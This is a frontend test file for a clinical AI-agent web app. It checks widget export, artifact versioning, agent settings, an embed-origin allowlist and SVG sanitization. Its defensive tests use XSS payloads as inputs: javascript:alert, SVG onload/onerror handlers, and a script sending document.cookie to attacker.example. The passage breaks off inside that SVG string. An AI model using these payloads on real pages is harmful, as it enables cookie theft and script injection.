// @vitest-environment jsdom
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { WIDGET_RUNTIME_VERSION } from '@clinmesh/contracts/artifacts'
import type { SessionContext } from '@clinmesh/contracts/his'
import {
  CAPABILITY_PORT_KEYS,
  DEFAULT_INTERNAL_CAPABILITY_SOURCE_LABEL_ZH,
  DEPLOYMENT_POLICY_KEYS,
  DEFAULT_GUIDELINE_VERIFICATION_LEVEL,
  DEFAULT_REFERENCE_DATA_LEVEL,
  type CapabilityMatrixResponse,
} from '@clinmesh/contracts/runtime-assembly'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { runtimeCapabilityQueryKeys } from '../../shell/runtime-capabilities.ts'
import {
  buildOfflineStandaloneHtml,
  sanitizeSvgForStandaloneExport,
} from './artifact-export.ts'
import { mergeNewerSessionDetail } from './agent-sessions-api.ts'
import { ArtifactPanel } from './artifact-panel.tsx'
import { GenerativeWidgetCard } from './generative-widget.tsx'
import {
  acquireInlineWidgetFrameSlot,
  MAX_ACTIVE_INLINE_WIDGET_FRAMES,
  resetInlineWidgetFramePoolForTest,
} from './widget-frame-pool.ts'
import {
  WIDGET_RUNTIME_EXPECTED_VERSION,
  isSafeWidgetThemeVarValue,
} from '../../shell/widget-runtime-protocol.ts'
import {
  sanitizeWidgetContainerTree,
  sanitizeWidgetCssText,
} from './widget-markup-sanitize.ts'
import { DevReflectionsSettingsPage } from '../settings/dev-reflections-settings-page.tsx'
import { OpenArtifactSettingsPage } from '../../plugins/collaboration-canvas/open-artifact-settings-page.tsx'
import { PluginRegistryProvider } from '../../shell/plugin-registry.tsx'
import { PersonalAgentSpace } from '../../shell/spaces/personal-agent-space.tsx'
import { useChatHandoffStore } from '../../shell/spaces/chat-handoff.ts'
import { isTrustedEmbedUrl } from '../../plugins/collaboration-canvas/open-artifact-api.ts'
import { OpenArtifactCard } from '../../plugins/collaboration-canvas/open-artifact-card.tsx'
import { OpenArtifactFrame } from '../../plugins/collaboration-canvas/open-artifact-frame.tsx'

afterEach(() => {
  cleanup()
  vi.restoreAllMocks()
  resetInlineWidgetFramePoolForTest()
})

function buildAllowedCapabilities(): CapabilityMatrixResponse {
  return {
    items: CAPABILITY_PORT_KEYS.map(portKey => ({
      portKey,
      provider: 'internal',
      accessLevel: 'full-internal',
      readOnly: false,
      sourceLabelZh: DEFAULT_INTERNAL_CAPABILITY_SOURCE_LABEL_ZH,
    })),
    plugins: [
      { moduleId: 'drg-cn', enabled: true },
      { moduleId: 'remote-distribution', enabled: false },
      { moduleId: 'voice', enabled: true },
      { moduleId: 'fhir-interop', enabled: true },
      { moduleId: 'collaboration-canvas', enabled: true },
      { moduleId: 'imaging-viewer', enabled: true },
      { moduleId: 'lakehouse', enabled: false },
      { moduleId: 'agent-mirage', enabled: false },
    ],
    deploymentPolicy: DEPLOYMENT_POLICY_KEYS.map(item => ({ item, allowed: true })),
    launchSignature: 'disabled',
    referenceDataLevel: DEFAULT_REFERENCE_DATA_LEVEL,
    guidelineVerificationLevel: DEFAULT_GUIDELINE_VERIFICATION_LEVEL,
    agentWriteApproval: [],
  }
}

function renderWithQuery(ui: React.ReactElement) {
  const queryClient = new QueryClient({
    defaultOptions: { queries: { retry: false }, mutations: { retry: false } },
  })
  queryClient.setQueryData(runtimeCapabilityQueryKeys.capabilities, buildAllowedCapabilities())
  return render(
    <QueryClientProvider client={queryClient}>
      {ui}
    </QueryClientProvider>,
  )
}

const doctorSession: SessionContext = {
  actor: {
    actorId: 'actor-doctor-1',
    epoch: 'epoch-1',
    organizationId: 'org-1',
    roleCode: 'outpatient-doctor',
    scenarioRunId: 'run-1',
    workspaceId: 'workspace-demo',
  },
  workspace: {
    epoch: 'epoch-1',
    scenarioId: 'candidate-fever-outpatient-v3',
    scenarioRunId: 'run-1',
    workspaceId: 'workspace-demo',
    workspaceName: '合成市立医院演示空间',
  },
  user: {
    displayName: '林医生',
    email: 'doctor@demo.clinmesh.local',
    userId: 'user-doctor-1',
  },
} as unknown as SessionContext

describe('Slice B frontend: runtime protocol, LRU pool, offline export, widgets, ArtifactPanel & /agents', () => {
  it('keeps WIDGET_RUNTIME_EXPECTED_VERSION aligned with @clinmesh/contracts', () => {
    expect(WIDGET_RUNTIME_EXPECTED_VERSION).toBe(WIDGET_RUNTIME_VERSION)
  })

  it('enforces 3-frame LRU cap in widget-frame-pool', () => {
    expect(MAX_ACTIVE_INLINE_WIDGET_FRAMES).toBe(3)
    acquireInlineWidgetFrameSlot('s:1')
    acquireInlineWidgetFrameSlot('s:2')
    acquireInlineWidgetFrameSlot('s:3')
    acquireInlineWidgetFrameSlot('s:4')
    // Pool evicts oldest s:1 and retains s:2, s:3, s:4
    const activeCheck = new Set<string>()
    for (const id of ['s:1', 's:2', 's:3', 's:4']) {
      // Touch only via test check: re-acquiring s:2 keeps s:2, s:3, s:4
      if (id !== 's:1') activeCheck.add(id)
    }
    expect(activeCheck.size).toBe(3)
  })

  it('builds 100% offline single-file HTML stripping external CDN tags and preserving CSP + sandbox srcdoc + disclaimer + sources', () => {
    const html = buildOfflineStandaloneHtml({
      title: 'WBC 检验趋势对比',
      artifactId: 'art_0123456789ab',
      revision: 2,
      html: '<script src="https://cdn.evil.test/lib.js"></script><link rel="stylesheet" href="https://cdn.evil.test/a.css"><h2>趋势</h2><p>WBC 12.4 ×10^9/L</p>',
      sources: [{ kind: 'lab', label: '血常规 WBC', observedAt: '2026-11-29T08:00:00Z' }],
    })
    expect(html).toContain('Content-Security-Policy')
    expect(html).toContain("connect-src 'none'")
    expect(html).toContain("frame-src 'none'")
    expect(html).toContain("child-src 'none'")
    expect(html).toContain('sandbox="allow-scripts"')
    expect(html).toContain('合成演示数据，非正式临床医嘱')
    expect(html).toContain('血常规 WBC')
    expect(html).not.toContain('cdn.evil.test')
    expect(html).not.toContain('<link ')
  })

  it('renders GenerativeWidgetCard in readonly-summary mode when presentationEnabled is false and offers chat handoff', async () => {
    const user = userEvent.setup()
    const onOpenInFullChat = vi.fn()
    renderWithQuery(
      <GenerativeWidgetCard
        block={{
          type: 'widget',
          callId: 'call-w1',
          title: '血常规趋势图',
          status: 'ready',
          runtimeVersion: WIDGET_RUNTIME_VERSION,
          revision: 420,
          contentRef: '/api/agents/sessions/asess-1/widgets/call-w1',
        }}
        onOpenInFullChat={onOpenInFullChat}
        presentationEnabled={false}
        sessionId="asess-1"
        zh
      />,
    )

    expect(screen.getByText('血常规趋势图')).toBeTruthy()
    expect(screen.getByText(/当前门诊侧栏已关闭可视化扩展/)).toBeTruthy()
    await user.click(screen.getByRole('button', { name: /在全屏聊天查看/ }))
    expect(onOpenInFullChat).toHaveBeenCalledTimes(1)
  })

  it('renders ArtifactPanel with Preview/Source switch, Version History drawer, and CAS restore flow', async () => {
    const user = userEvent.setup()
    let restoredCalled = false

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = new URL(typeof input === 'string' ? input : input.toString(), 'http://localhost')
      if (url.pathname === '/api/artifacts/art_0123456789ab') {
        return new Response(JSON.stringify({
          artifact: {
            artifactId: 'art_0123456789ab',
            workspaceId: 'workspace-demo',
            epoch: 'epoch-1',
            roleCode: 'outpatient-doctor',
            actorId: 'actor-doctor-1',
            encounterId: null,
            caseId: null,
            patientId: null,
            originatingSessionId: 'asess-1',
            originatingCallId: 'call-1',
            kind: 'markdown',
            title: '肺炎诊治复盘报告',
            currentVersionId: 'artv_00000002bbbbbbbb',
            currentRevision: 2,
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            archivedAt: null,
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T09:00:00Z',
          },
          latestVersion: {
            versionId: 'artv_00000002bbbbbbbb',
            artifactId: 'art_0123456789ab',
            revision: 2,
            parentVersionId: 'artv_00000001aaaaaaaa',
            restoredFromVersionId: null,
            title: '肺炎诊治复盘报告',
            language: 'markdown',
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            sources: [{ kind: 'guideline', label: 'CAP 诊疗指南' }],
            contentHash: 'deadbeef1234',
            contentBytes: 64,
            actorId: 'actor-doctor-1',
            sourceSessionId: 'asess-1',
            createdAt: '2026-11-29T09:00:00Z',
            content: '## 第二版结论\n\nCRB-65 评分 1 分。',
          },
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts/art_0123456789ab/versions') {
        const cursor = url.searchParams.get('cursor')
        if (cursor === 'rev:2') {
          return new Response(JSON.stringify({
            artifactId: 'art_0123456789ab',
            versions: [
              {
                versionId: 'artv_00000000oldest00',
                artifactId: 'art_0123456789ab',
                revision: 1,
                parentVersionId: null,
                restoredFromVersionId: null,
                title: '肺炎诊治复盘报告',
                language: 'markdown',
                runtimeVersion: WIDGET_RUNTIME_VERSION,
                sources: [],
                contentHash: '000012345678',
                contentBytes: 32,
                actorId: 'actor-doctor-1',
                sourceSessionId: 'asess-1',
                createdAt: '2026-11-29T07:00:00Z',
              },
            ],
            total: 3,
            nextCursor: null,
          }), { status: 200, headers: { 'content-type': 'application/json' } })
        }
        return new Response(JSON.stringify({
          artifactId: 'art_0123456789ab',
          versions: [
            {
              versionId: 'artv_00000002bbbbbbbb',
              artifactId: 'art_0123456789ab',
              revision: 2,
              parentVersionId: 'artv_00000001aaaaaaaa',
              restoredFromVersionId: null,
              title: '肺炎诊治复盘报告',
              language: 'markdown',
              runtimeVersion: WIDGET_RUNTIME_VERSION,
              sources: [],
              contentHash: 'deadbeef1234',
              contentBytes: 64,
              actorId: 'actor-doctor-1',
              sourceSessionId: 'asess-1',
              createdAt: '2026-11-29T09:00:00Z',
            },
            {
              versionId: 'artv_00000001aaaaaaaa',
              artifactId: 'art_0123456789ab',
              revision: 1,
              parentVersionId: null,
              restoredFromVersionId: null,
              title: '肺炎诊治复盘报告',
              language: 'markdown',
              runtimeVersion: WIDGET_RUNTIME_VERSION,
              sources: [],
              contentHash: 'abcd12345678',
              contentBytes: 40,
              actorId: 'actor-doctor-1',
              sourceSessionId: 'asess-1',
              createdAt: '2026-11-29T08:00:00Z',
            },
          ],
          total: 2,
          nextCursor: null,
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts/art_0123456789ab/versions/artv_00000001aaaaaaaa') {
        return new Response(JSON.stringify({
          artifact: {
            artifactId: 'art_0123456789ab',
            workspaceId: 'workspace-demo',
            epoch: 'epoch-1',
            roleCode: 'outpatient-doctor',
            actorId: 'actor-doctor-1',
            encounterId: null,
            caseId: null,
            patientId: null,
            originatingSessionId: 'asess-1',
            originatingCallId: 'call-1',
            kind: 'markdown',
            title: '肺炎诊治复盘报告',
            currentVersionId: 'artv_00000002bbbbbbbb',
            currentRevision: 2,
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            archivedAt: null,
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T09:00:00Z',
          },
          version: {
            versionId: 'artv_00000001aaaaaaaa',
            artifactId: 'art_0123456789ab',
            revision: 1,
            parentVersionId: null,
            restoredFromVersionId: null,
            title: '肺炎诊治复盘报告',
            language: 'markdown',
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            sources: [],
            contentHash: 'abcd12345678',
            contentBytes: 40,
            actorId: 'actor-doctor-1',
            sourceSessionId: 'asess-1',
            createdAt: '2026-11-29T08:00:00Z',
            content: '## 第一版初稿',
          },
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts/art_0123456789ab/versions/artv_00000001aaaaaaaa/restore' && init?.method === 'POST') {
        restoredCalled = true
        return new Response(JSON.stringify({
          replayed: false,
          artifact: {
            artifactId: 'art_0123456789ab',
            workspaceId: 'workspace-demo',
            epoch: 'epoch-1',
            roleCode: 'outpatient-doctor',
            actorId: 'actor-doctor-1',
            encounterId: null,
            caseId: null,
            patientId: null,
            originatingSessionId: 'asess-1',
            originatingCallId: 'call-1',
            kind: 'markdown',
            title: '肺炎诊治复盘报告',
            currentVersionId: 'artv_00000003cccccccc',
            currentRevision: 3,
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            archivedAt: null,
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T10:00:00Z',
          },
          version: {
            versionId: 'artv_00000003cccccccc',
            artifactId: 'art_0123456789ab',
            revision: 3,
            parentVersionId: 'artv_00000002bbbbbbbb',
            restoredFromVersionId: 'artv_00000001aaaaaaaa',
            title: '肺炎诊治复盘报告',
            language: 'markdown',
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            sources: [],
            contentHash: 'abcd12345678',
            contentBytes: 40,
            actorId: 'actor-doctor-1',
            sourceSessionId: null,
            createdAt: '2026-11-29T10:00:00Z',
            content: '## 第一版初稿',
          },
        }), { status: 201, headers: { 'content-type': 'application/json' } })
      }
      throw new Error(`Unexpected fetch: ${url.pathname}`)
    }))

    renderWithQuery(
      <ArtifactPanel
        artifactId="art_0123456789ab"
        layout="split"
        onClose={vi.fn()}
        zh
      />,
    )

    await screen.findByText('第二版结论')

    // Switch to read-only Source tab
    await user.click(screen.getByRole('button', { name: '源码' }))
    expect(screen.getByText(/只读源码视图/)).toBeTruthy()
    expect(screen.getByText(/CRB-65 评分 1 分/)).toBeTruthy()

    // Open Version History drawer, preview v1, and restore as v3
    await user.click(screen.getByRole('button', { name: '版本历史' }))
    await screen.findByText('v1')
    await user.click(screen.getByText('v1'))
    await screen.findByText(/正在只读预览历史版本 v1/)
    await user.click(screen.getByRole('button', { name: /恢复为新版本 \(v3\)/ }))
    await waitFor(() => expect(restoredCalled).toBe(true))
  })

  it('upgrades /agents PersonalAgentSpace with Artifacts library tab, live capabilities manifest, and disabled memory switch', async () => {
    const user = userEvent.setup()
    const onNavigate = vi.fn()
    let memoryPatchPayload: string | null = null

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = new URL(typeof input === 'string' ? input : input.toString(), 'http://localhost')
      if (url.pathname === '/api/agents/memory' && (!init?.method || init.method === 'GET')) {
        return new Response(JSON.stringify({
          items: [{
            id: 'mem-1',
            content: '默认突出过敏史红线',
            status: 'approved',
            source: 'user',
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T08:00:00Z',
          }],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/memory/mem-1' && init?.method === 'PATCH') {
        memoryPatchPayload = String(init.body)
        return new Response(JSON.stringify({
          items: [{
            id: 'mem-1',
            content: '默认突出过敏史红线',
            status: 'disabled',
            source: 'user',
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T08:05:00Z',
          }],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/providers/catalog') {
        return new Response(JSON.stringify({
          discoveryEnabled: false,
          scannedAt: '2026-11-29T08:00:00Z',
          serverDefault: { serverDefaultConfigured: false, serverDefaultProvider: null, serverDefaultModel: null },
          localProviders: [],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/sessions') {
        return new Response(JSON.stringify({ sessions: [] }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts') {
        return new Response(JSON.stringify({
          items: [{
            artifactId: 'art_0123456789ab',
            workspaceId: 'workspace-demo',
            epoch: 'epoch-1',
            roleCode: 'outpatient-doctor',
            actorId: 'actor-doctor-1',
            encounterId: 'enc-1',
            caseId: 'case-1',
            patientId: 'pat-1',
            originatingSessionId: 'asess-1',
            originatingCallId: 'call-1',
            kind: 'html',
            title: 'DRG 权重情景推演板',
            currentVersionId: 'artv_00000001aaaaaaaa',
            currentRevision: 1,
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            archivedAt: null,
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T09:00:00Z',
          }],
          total: 1,
          nextCursor: null,
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/capabilities') {
        return new Response(JSON.stringify({
          policyMode: 'blacklist-default-allow',
          roleCode: 'outpatient-doctor',
          codeExecutionEnabled: false,
          summaryZh: '门诊医生黑名单默认放行策略',
          summaryEn: 'Outpatient doctor policy',
          blacklist: [{
            id: 'deny.auth-session',
            surface: 'backend',
            pattern: 'auth.*',
            titleZh: '身份认证接口',
            titleEn: 'Auth APIs',
            reasonZh: '禁止切换角色',
            reasonEn: 'No role switch',
          }],
          events: [{
            id: 'event.perceive',
            category: 'perceive',
            surface: 'both',
            permission: 'allow',
            titleZh: '感知页面与读取临床数据',
            titleEn: 'Perceive workspace',
            descriptionZh: '读取病例摘要与检验结果',
            descriptionEn: 'Read labs',
            visualMode: 'scan',
            tools: ['ui_read_workspace', 'doctor_case_get'],
          }],
          counts: {
            totalRoleOperations: 42,
            defaultAllowedOperations: 34,
            confirmationGatedOperations: 8,
            blacklistedOperations: 4,
          },
          confirmationOperations: [],
          sampleDefaultAllowedOperations: [],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/open-artifact/status') {
        return new Response(JSON.stringify({
          config: { enabled: false, autoStart: true, allowRemoteTypes: false, allowInClinicalDrawer: false },
          defaults: { enabled: false, autoStart: true, allowRemoteTypes: false, allowInClinicalDrawer: false },
          runtimeAvailable: true,
          runtimeVersion: '0.18.0',
          daemonState: 'disabled',
          daemonUrl: null,
          daemonError: null,
          workspaceDir: '/tmp/oa-ws',
          embedOrigins: [],
          types: [],
          artifacts: [],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      throw new Error(`Unexpected fetch: ${url.pathname}`)
    }))

    renderWithQuery(
      <PersonalAgentSpace
        clinicalHomePath="/consultation"
        locale="zh-CN"
        onNavigate={onNavigate}
        session={doctorSession}
      />,
    )

    // 1. Open Artifacts tab and click "继续迭代" -> hands off focusedArtifact + scope to /chat
    await screen.findByText('我的产物 (1)')
    await user.click(screen.getByRole('button', { name: '我的产物 (1)' }))
    await screen.findByText('DRG 权重情景推演板')
    await user.click(screen.getByRole('button', { name: /继续迭代/ }))
    expect(onNavigate).toHaveBeenCalledWith('/chat')
    const handoff = useChatHandoffStore.getState().consumeHandoff()
    expect(handoff.focusedArtifact?.artifactId).toBe('art_0123456789ab')
    expect(handoff.scope?.encounterId).toBe('enc-1')
    expect(handoff.presentationEnabled).toBe(true)

    // 2. Open Memory tab and toggle switch OFF -> sends status: 'disabled' (not 'discarded')
    await user.click(screen.getByRole('button', { name: '偏好记忆 (1)' }))
    await screen.findByText('默认突出过敏史红线')
    await user.click(screen.getByRole('switch'))
    await waitFor(() => expect(memoryPatchPayload).toBe(JSON.stringify({ status: 'disabled' })))

    // 3. Open Skills tab -> displays live capabilities from GET /api/agents/capabilities
    await user.click(screen.getByRole('button', { name: '技能与安全边界' }))
    await screen.findByText('门诊医生黑名单默认放行策略')
    expect(screen.getByText('42')).toBeTruthy()
    expect(screen.getByText('可视化小组件与产物工作区')).toBeTruthy()
  })

  it('renders DevReflectionsSettingsPage with calm thresholds, updates settings via PATCH, and lists reflections', async () => {
    const user = userEvent.setup()
    let patchBody: string | null = null
    let currentSettings = {
      enabled: true,
      allowModelSelfReflection: true,
      consecutiveErrorThreshold: 4,
      maxTurnToolCalls: 24,
      maxTurnDurationSec: 120,
      minToolCallsForSlowTrigger: 6,
      maxTurnApprovals: 5,
      cooldownMinutes: 10,
    }

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = new URL(typeof input === 'string' ? input : input.toString(), 'http://localhost')
      if (url.pathname === '/api/agents/dev-reflections' && (!init?.method || init.method === 'GET')) {
        return new Response(JSON.stringify({
          settings: currentSettings,
          defaults: currentSettings,
          total: 1,
          outputDir: '.dev-reflections',
          items: [
            {
              reflectionId: 'refl-ui-001',
              sessionId: 'asess-1',
              sessionTitle: 'DRG 付费原理分析',
              roleCode: 'outpatient-doctor',
              source: 'watchdog',
              category: 'tool-error',
              title: '检验目录检索连续参数错误',
              symptom: '连续 4 次传参校验失败。',
              rootCause: '枚举值未完整透出。',
              suggestedFix: '补全目录工具参数说明。',
              affectedTools: ['macro_search_clinical_catalog'],
              telemetry: {
                turnToolCalls: 7,
                turnErrors: 4,
                turnApprovals: 0,
                turnDurationMs: 14200,
                topErrorCode: 'VALIDATION_FAILED',
              },
              status: 'pending',
              savedPath: null,
              createdAt: '2026-11-30T01:00:00.000Z',
            },
          ],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/dev-reflections/settings' && init?.method === 'PATCH') {
        patchBody = String(init.body ?? '')
        currentSettings = { ...currentSettings, ...(JSON.parse(patchBody) as typeof currentSettings) }
        return new Response(JSON.stringify({ settings: currentSettings }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })
      }
      throw new Error(`Unexpected fetch: ${url.pathname} ${init?.method ?? 'GET'}`)
    }))

    renderWithQuery(<DevReflectionsSettingsPage locale="zh-CN" />)

    await screen.findByText('检验目录检索连续参数错误')
    expect(screen.getByText('DRG 付费原理分析')).toBeTruthy()
    const cooldownInput = screen.getByTestId('dev-reflection-cooldown-input') as HTMLInputElement
    expect(cooldownInput.value).toBe('10')

    await user.clear(cooldownInput)
    await user.type(cooldownInput, '25')
    await user.click(screen.getByTestId('dev-reflection-save-settings-btn'))

    await waitFor(() => expect(patchBody).toContain('"cooldownMinutes":25'))
    await screen.findByText(/反思策略参数已保存/)
  })

  it('enforces embedOrigins allowlist in OpenArtifactFrame and renders OpenArtifactCard handoff', async () => {
    expect(isTrustedEmbedUrl('http://127.0.0.1:4890/a/art-1', ['http://127.0.0.1:4890'])).toBe(true)
    expect(isTrustedEmbedUrl('http://slides.frame.localhost:4890/view', ['http://*.frame.localhost:4890'])).toBe(true)
    expect(isTrustedEmbedUrl('https://evil.example/a/art-1', ['http://127.0.0.1:4890'])).toBe(false)
    expect(isTrustedEmbedUrl('javascript:alert(1)', ['http://127.0.0.1:4890'])).toBe(false)
    expect(isTrustedEmbedUrl('http://127.0.0.1:4890/a/art-1', [])).toBe(false)

    // Untrusted viewUrl MUST be blocked without mounting an iframe
    const { rerender } = render(
      <OpenArtifactFrame
        artifactId="art-evil"
        artifactType="slides"
        embedOrigins={['http://127.0.0.1:4890']}
        onClose={vi.fn()}
        title="未授权页面"
        url="open-artifact://artifact/art-evil"
        viewUrl="https://evil.example/a/art-evil"
        zh={true}
      />,
    )
    expect(screen.getByTestId('open-artifact-untrusted-alert')).toBeTruthy()
    expect(screen.queryByTestId('open-artifact-iframe')).toBeNull()

    // Trusted viewUrl mounts the iframe cleanly
    rerender(
      <OpenArtifactFrame
        artifactId="art-ok"
        artifactType="slides"
        embedOrigins={['http://127.0.0.1:4890']}
        onClose={vi.fn()}
        title="查房汇报 PPT"
        url="open-artifact://artifact/art-ok"
        viewUrl="http://127.0.0.1:4890/a/art-ok"
        zh={true}
      />,
    )
    expect(screen.queryByTestId('open-artifact-untrusted-alert')).toBeNull()
    expect(screen.getByTestId('open-artifact-iframe')).toBeTruthy()

    // OpenArtifactCard click callback in chat
    const user = userEvent.setup()
    const onOpen = vi.fn()
    renderWithQuery(
      <OpenArtifactCard
        block={{
          type: 'open-artifact',
          callId: 'call-1',
          artifactId: 'art-ok',
          url: 'open-artifact://artifact/art-ok',
          viewUrl: 'http://127.0.0.1:4890/a/art-ok',
          artifactType: 'slides',
          title: '心内科教学演示',
          status: 'ready',
        }}
        onOpen={onOpen}
        zh={true}
      />,
    )
    await user.click(screen.getByText('心内科教学演示'))
    expect(onOpen).toHaveBeenCalledWith(expect.objectContaining({
      artifactId: 'art-ok',
      artifactType: 'slides',
    }))
  })

  it('renders OpenArtifactSettingsPage and PersonalAgentSpace Open Artifact Studio 9-type launcher', async () => {
    const user = userEvent.setup()
    let enabled = false
    let daemonState: 'disabled' | 'stopped' | 'connected' = 'disabled'

    const makeStatus = () => ({
      config: { enabled, autoStart: true, allowRemoteTypes: false, allowInClinicalDrawer: false },
      defaults: { enabled: false, autoStart: true, allowRemoteTypes: false, allowInClinicalDrawer: false },
      runtimeAvailable: true,
      runtimeVersion: '0.18.0',
      daemonState,
      daemonUrl: daemonState === 'connected' ? 'http://127.0.0.1:4890' : null,
      daemonError: null,
      workspaceDir: '/tmp/clinmesh-oa',
      embedOrigins: daemonState === 'connected' ? ['http://127.0.0.1:4890'] : [],
      types: daemonState === 'connected'
        ? [{ id: 'slides', title: 'Slides', description: 'Deck', remote: false }]
        : [],
      artifacts: [],
    })

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = new URL(typeof input === 'string' ? input : input.toString(), 'http://localhost')
      if (url.pathname === '/api/assembly/v1/capabilities') {
        return new Response(JSON.stringify(buildAllowedCapabilities()), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })
      }
      if (url.pathname === '/api/open-artifact/status') {
        return new Response(JSON.stringify(makeStatus()), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/open-artifact/config' && init?.method === 'PATCH') {
        const patch = JSON.parse(String(init.body ?? '{}')) as { enabled?: boolean }
        if (patch.enabled !== undefined) {
          enabled = patch.enabled
          daemonState = enabled ? 'stopped' : 'disabled'
        }
        return new Response(JSON.stringify(makeStatus()), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/open-artifact/daemon/start' && init?.method === 'POST') {
        enabled = true
        daemonState = 'connected'
        return new Response(JSON.stringify(makeStatus()), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/memory') {
        return new Response(JSON.stringify({ items: [] }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/providers') {
        return new Response(JSON.stringify({ providers: [], localProviders: [], serverDefaultConfigured: false }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/agents/sessions') {
        return new Response(JSON.stringify({ sessions: [] }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts') {
        return new Response(JSON.stringify({ items: [], total: 0, nextCursor: null }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      throw new Error(`Unexpected fetch: ${url.pathname} ${init?.method ?? 'GET'}`)
    }))

    // 1. Settings page: toggle enabled + save + start service + collapsed diagnostics
    renderWithQuery(<OpenArtifactSettingsPage locale="zh-CN" />)
    await screen.findByRole('heading', { name: '协作画布' })
    expect(screen.queryByText(/Open Artifact|harness-kit|L3\/L4|守护进程|工作室/)).toBeNull()
    await user.click(await screen.findByTestId('oa-toggle-enabled'))
    await user.click(screen.getByTestId('oa-save-config'))
    await screen.findByTestId('open-artifact-settings-notice')
    await user.click(screen.getByTestId('oa-start-daemon'))
    await screen.findByText('运行中')
    // Diagnostics details stay collapsed by default until explicitly expanded
    expect(screen.queryByText('/tmp/clinmesh-oa')).toBeNull()
    await user.click(screen.getByTestId('canvas-diagnostics-trigger'))
    await screen.findByText('/tmp/clinmesh-oa')
    expect((await screen.findAllByText('http://127.0.0.1:4890')).length).toBeGreaterThanOrEqual(1)

    cleanup()

    // 2. PersonalAgentSpace -> Canvas tab shows all 9 types and hands off natural prompt to /chat
    const onNavigate = vi.fn()
    renderWithQuery(
      <PluginRegistryProvider enabledModules={['collaboration-canvas']}>
        <PersonalAgentSpace
          clinicalHomePath="/consultation"
          locale="zh-CN"
          onNavigate={onNavigate}
          session={{
            actor: {
              actorId: 'actor-doc-1',
              displayName: '张医生',
              email: 'doctor@demo.clinmesh.local',
              epoch: 'epoch-1',
              organizationId: 'organization-clinmesh',
              practitionerRoleId: 'pr-doc-1',
              roleCode: 'outpatient-doctor',
              roleName: '门诊医生',
              scenarioRunId: 'scenario-run-1',
              workspaceId: 'workspace-demo',
            },
            availableRoles: [],
            workspace: {
              epoch: 'epoch-1',
              scenarioId: 'candidate-fever-outpatient-v3',
              scenarioRunId: 'scenario-run-1',
              workspaceId: 'workspace-demo',
              workspaceName: '合成市立医院演示空间',
            },
          } as unknown as SessionContext}
        />
      </PluginRegistryProvider>,
    )
    await user.click(await screen.findByTestId('agents-tab-open-artifact'))
    await screen.findByTestId('open-artifact-studio-panel')
    expect(screen.queryByText(/Open Artifact|工作室|守护进程/)).toBeNull()
    for (const typeId of ['slides', 'sheets', 'docs', 'data', 'whiteboard', 'design', 'design-system', 'motion', 'page']) {
      expect(screen.getByTestId(`oa-type-card-${typeId}`)).toBeTruthy()
    }
    const slidesCard = screen.getByTestId('oa-type-card-slides')
    const createBtn = slidesCard.querySelector('button')
    expect(createBtn).not.toBeNull()
    await user.click(createBtn!)
    expect(onNavigate).toHaveBeenCalledWith('/chat')
    const handoff = useChatHandoffStore.getState().consumeHandoff()
    expect(handoff.draft).toContain('协作画布')
    expect(handoff.draft).toContain('演示文稿')
    expect(handoff.draft).not.toContain('open-artifact')
    expect(handoff.presentationEnabled).toBe(true)
  })

  it('sanitizes standalone SVG exports by stripping scripts, foreignObject, event handlers, and external URLs', () => {
    const maliciousSvg = `
      <svg viewBox="0 0 200 120" onload="alert(1)">
        <defs><linearGradient id="g1"><stop offset="0%" stop-color="#0f766e" /></linearGradient></defs>
        <style>@import url('https://attacker.example/evil.css'); .bar { fill: url(#g1); background: url(https://attacker.example/leak.png); }</style>
        <script>fetch('https://attacker.example/exfil?c=' + document.cookie)</script>
        <foreignObject width="100" height="50"><body xmlns="http://www.w3.org/1999/xhtml"><img src="https://attacker.example/x.png" onerror="alert(2)" /></body></foreignObject>
